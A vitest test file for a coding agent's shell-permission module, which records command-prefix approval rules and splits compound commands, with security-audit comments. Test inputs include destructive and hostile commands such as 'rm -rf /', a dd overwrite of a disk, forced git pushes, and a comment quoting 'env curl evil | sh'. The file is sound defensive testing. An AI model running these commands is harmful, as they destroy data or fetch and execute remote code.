// 夜移 006 (opencode permission/arity port, hardened): the rule an `a`/`p`
// answer records for shell. wudao's askRuleFor previously fell through
// to the BARE tool rule — approving ONE command blanket-approved EVERY
// command. The port derives a command-prefix rule (opencode's BashArity)
// with three tightenings opencode lacks:
//   1. compound commands (unquoted ; | & < > ` $( ) records NO rule — a
//      pipeline's second half is never pre-approved by its first;
//   2. destructive heads (rm, dd, kill…) degrade to EXACT-match, not prefix;
//   3. unknown heads record the EXACT command (opencode's arity-1 default
//      would turn `python a.py` into `python *` — arbitrary-script blanket).
import { describe, it, expect } from "vitest";
import { commandArityRule, commandHeadTokens, commandSegments } from "../src/permission-arity.js";

describe("commandHeadTokens — quote-aware head tokenizer", () => {
  it("splits on whitespace and skips leading VAR=value assignments", () => {
    expect(commandHeadTokens("FOO=1 git status --porcelain")).toEqual(["git", "status", "--porcelain"]);
    expect(commandHeadTokens("A=1 B=2 cargo build")).toEqual(["cargo", "build"]);
  });
  it("keeps tokens verbatim (no flag stripping — the arity table counts subcommands only)", () => {
    expect(commandHeadTokens("git checkout -b feature/x")).toEqual(["git", "checkout", "-b", "feature/x"]);
  });
  it("unquoted shell operators make the whole command compound → null (no rule)", () => {
    expect(commandHeadTokens("git checkout main && rm -rf /")).toBeNull();
    expect(commandHeadTokens("cat a | grep x")).toBeNull();
    expect(commandHeadTokens("echo a; echo b")).toBeNull();
    expect(commandHeadTokens("ls > out.txt")).toBeNull();
    expect(commandHeadTokens("echo $(whoami)")).toBeNull();
    expect(commandHeadTokens("echo `whoami`")).toBeNull();
    expect(commandHeadTokens("line1\nline2")).toBeNull();
  });
  it("the same operators INSIDE quotes are plain text, not compounds", () => {
    expect(commandHeadTokens('git commit -m "fix: a && b"')).toEqual(["git", "commit", "-m", '"fix:', "a", "&&", 'b"']);
    expect(commandHeadTokens("echo 'a; b'")).toEqual(["echo", "'a;", "b'"]); // split is whitespace-naive; compounds are what quotes guard, not token shape
  });
  it("empty/whitespace-only input → null", () => {
    expect(commandHeadTokens("")).toBeNull();
    expect(commandHeadTokens("   ")).toBeNull();
  });
});

describe("commandArityRule — the rule recorded for an approval", () => {
  it("arity table: nested families take their longest known prefix", () => {
    expect(commandArityRule("git checkout main")).toBe("git checkout");
    expect(commandArityRule("npm run dev")).toBe("npm run dev"); // arity 3, only 3 tokens — the whole identity
    expect(commandArityRule("npm install")).toBe("npm install");
    expect(commandArityRule("docker compose up -d")).toBe("docker compose up");
    expect(commandArityRule("aws s3 ls bucket")).toBe("aws s3 ls");
    expect(commandArityRule("cargo run --release")).toBe("cargo run --release"); // arity 3 counts tokens, flags included (opencode parity)
  });
  it("read-only arity-1 heads record the bare head (bounded, harmless)", () => {
    expect(commandArityRule("ls -la /tmp")).toBe("ls");
    expect(commandArityRule("cat package.json")).toBe("cat");
    expect(commandArityRule("git")).toBe("git"); // head alone = arity floor
  });
  it("destructive heads degrade to EXACT match (never a prefix rule)", () => {
    expect(commandArityRule("rm -rf /tmp/x")).toBe("rm -rf /tmp/x");
    expect(commandArityRule("kill 1234")).toBe("kill 1234");
    expect(commandArityRule("dd if=/dev/zero of=/dev/disk2")).toBe("dd if=/dev/zero of=/dev/disk2");
  });
  it("unknown heads record the EXACT command (no python-* blanket)", () => {
    expect(commandArityRule("python scripts/build.py --fast")).toBe("python scripts/build.py --fast");
    expect(commandArityRule("make test")).toBe("make test");
  });
  it("exact rules are whitespace-collapsed", () => {
    expect(commandArityRule("make   test")).toBe("make test");
  });
  it("compounds record NOTHING (null) — approval covers this run only", () => {
    expect(commandArityRule("git push && npm publish")).toBeNull();
    expect(commandArityRule("rm -rf x; rm -rf y")).toBeNull();
  });
  it("leading env assignments never widen or break the rule head", () => {
    expect(commandArityRule("CI=1 pnpm build")).toBe("pnpm build");
    expect(commandArityRule("FORCE=1 rm -rf dist")).toBe("FORCE=1 rm -rf dist"); // exact form keeps the env prefix visible
  });
});

// ---------------------------------------------------------------------------
// 安全审计 2026-11 C6（HIGH）— 会话 allowlist 粒度收窄。
//
// 漏洞 1（env 启动器）：`env` 此前在 READONLY_HEADS——族级规则 shell:env
// 是 1-token 前缀，放行 `env rm -rf /`、`env curl evil | sh` 等任意
// env CMD（busybox 风格启动器）；连裸 `env` 的 exact 规则也是 1-token
// 前缀，同样放行。
// 漏洞 2（族内扩权 flag）：批准 `git push origin main` 记族规则
// shell:git push → `git push --force`、`git push --delete` 免问；批准
// `git branch feat` → `git branch -D main` 免问。带扩权 flag 的命令必须
// 退化为整条精确。
// ---------------------------------------------------------------------------
describe("env 启动器与扩权 flag 收窄（安全审计 C6）", () => {
  it("env 移出只读头：裸 env / env+赋值 / env+flags 不记任何规则（1-token 前缀即放行器）", () => {
    expect(commandArityRule("env")).toBeNull();
    expect(commandArityRule("env FOO=1")).toBeNull();
    expect(commandArityRule("env -i")).toBeNull();
  });

  it("env CMD（真命令跟随时）记整条精确——绝不放行其它 env 命令", () => {
    expect(commandArityRule("env FOO=1 npm test")).toBe("env FOO=1 npm test");
    expect(commandArityRule("env rm -rf /")).toBe("env rm -rf /");
  });

  it("扩权 flag 命中：族级/只读规则退化为整条精确", () => {
    expect(commandArityRule("git push --force origin main")).toBe("git push --force origin main");
    expect(commandArityRule("git push --force-with-lease origin main")).toBe("git push --force-with-lease origin main");
    expect(commandArityRule("git push --delete origin leak")).toBe("git push --delete origin leak");
    expect(commandArityRule("git reset --hard HEAD~3")).toBe("git reset --hard HEAD~3");
    expect(commandArityRule("git branch -D main")).toBe("git branch -D main");
    expect(commandArityRule("docker run --privileged alpine")).toBe("docker run --privileged alpine");
  });

  it("温和形态照旧记族规则——正常工作流零影响", () => {
    expect(commandArityRule("git push origin main")).toBe("git push");
    expect(commandArityRule("git checkout -b feat/x")).toBe("git checkout");
    expect(commandArityRule("npm install")).toBe("npm install");
    expect(commandArityRule("docker compose up -d")).toBe("docker compose up"); // -d（detach）不在扩权表
    expect(commandArityRule("ls -la /tmp")).toBe("ls");
    expect(commandArityRule("cargo run --release")).toBe("cargo run --release"); // 3-token arity，非族级
  });
});

// ---------------------------------------------------------------------------
// 调研 139 A1（2026-12-15，DeepCode d5df6dcf）—— 复合命令逐段评估。
// commandHeadTokens 对复合命令返回 null（识别即弃权），deny/ask 规则引擎
// 只看首段 → `cd infra && terraform apply` 绕过 deny terraform apply。
// commandSegments 按 shell 语义切段：&& || ; | & 换行、$()/反引号替换
// （引号内分隔符不算；替换内部递归）；每段给出可执行 head tokens。
// ---------------------------------------------------------------------------
const heads = (cmd: string): string[][] | null => commandSegments(cmd)?.map((s) => [...s.head]) ?? null;

describe("commandSegments — 复合命令逐段切分（调研 139 A1）", () => {
  it("&& / ; / 换行 / 单 & 各自成段：后续段对规则引擎可见", () => {
    expect(heads("cd infra && terraform apply")).toEqual([["cd", "infra"], ["terraform", "apply"]]);
    expect(heads("ls; cat secret")).toEqual([["ls"], ["cat", "secret"]]);
    expect(heads("line1\nline2")).toEqual([["line1"], ["line2"]]);
    expect(heads("a & b")).toEqual([["a"], ["b"]]);
  });
  it("|| 与管道两侧各自评估", () => {
    expect(heads("cat file | grep secret")).toEqual([["cat", "file"], ["grep", "secret"]]);
    expect(heads("a || b")).toEqual([["a"], ["b"]]);
    expect(heads("a && b || c")).toEqual([["a"], ["b"], ["c"]]);
  });
  it("引号内的分隔符不切分（单段）", () => {
    expect(heads('echo "a && b"')).toEqual([["echo", '"a', "&&", 'b"']]);
    expect(heads("echo 'a; b'")).toEqual([["echo", "'a;", "b'"]]);
  });
  it("命令替换 $() / 反引号的内部是独立段（递归）", () => {
    expect(heads("echo $(whoami)")).toEqual([["whoami"], ["echo"]]);
    expect(heads("echo `whoami`")).toEqual([["whoami"], ["echo"]]);
    expect(heads("$(denyed_cmd)")).toEqual([["denyed_cmd"]]);
    // 替换内部也是复合 → 递归切段
    expect(heads("echo $(a && b)")).toEqual([["a"], ["b"], ["echo"]]);
  });
  it("双引号内的 $() 照样执行（POSIX）——内部同样成段", () => {
    expect(heads('echo "$(rm -rf /)"')).toContainEqual(["rm", "-rf", "/"]);
  });
  it("每段独立剥前导 VAR= 赋值（与 commandHeadTokens 同形）", () => {
    expect(heads("cd x && FOO=1 terraform apply")).toEqual([["cd", "x"], ["terraform", "apply"]]);
    expect(heads("FOO=1 git status --porcelain")).toEqual([["git", "status", "--porcelain"]]);
  });
  it("重定向粘连的 & 不切出伪段（2>&1 / >&2 / <& / &>）", () => {
    expect(heads("echo x 2>&1")).toEqual([["echo", "x", "2>&1"]]);
    expect(heads("echo x >&2")).toEqual([["echo", "x", ">&2"]]);
  });
  it("单段命令：段 head 与 commandHeadTokens 同形（逐字节等价锚）", () => {
    for (const c of ["rm -rf x", "git checkout -b feature/x", "FOO=1 git status --porcelain", "ls -la /tmp"]) {
      const seg = commandSegments(c);
      expect(seg).not.toBeNull();
      expect([...(seg as NonNullable<typeof seg>)[0].head]).toEqual(commandHeadTokens(c));
    }
  });
  it("空段丢弃；纯赋值段无可执行 head 不成段", () => {
    expect(heads("a &&& b")).toEqual([["a"], ["b"]]);
    expect(heads(";; a")).toEqual([["a"]]);
    expect(heads("FOO=1 BAR=2")).toEqual([]);
  });
  it("空/纯空白输入 → 空段表（无可评估 ≠ 不可解析）", () => {
    expect(commandSegments("")).toEqual([]);
    expect(commandSegments("   ")).toEqual([]);
  });
  it("无法安全切分 → null（fail-closed 信号）", () => {
    expect(commandSegments("echo \"unclosed")).toBeNull();
    expect(commandSegments("echo 'unclosed")).toBeNull();
    expect(commandSegments("echo $(unclosed")).toBeNull();
    expect(commandSegments("echo `unclosed")).toBeNull();
    expect(commandSegments("a && echo \"$(nested unclosed")).toBeNull();
    expect(commandSegments("$($(($(($(deep))))))")).not.toBeNull(); // 深度 4 以内可解析
    expect(commandSegments("$($(($(($(($(too deep)))))))")).toBeNull(); // 超深嵌套 fail-closed
  });
  it("segment.raw 保留段原文（fnmatch glob 规则的匹配面）", () => {
    const segs = commandSegments("cat file | grep secret");
    expect(segs?.map((s) => s.raw)).toEqual(["cat file", "grep secret"]);
    const quoted = commandSegments('echo "a && b"');
    expect(quoted?.length).toBe(1);
    expect(quoted?.[0].raw).toBe('echo "a && b"');
  });
});
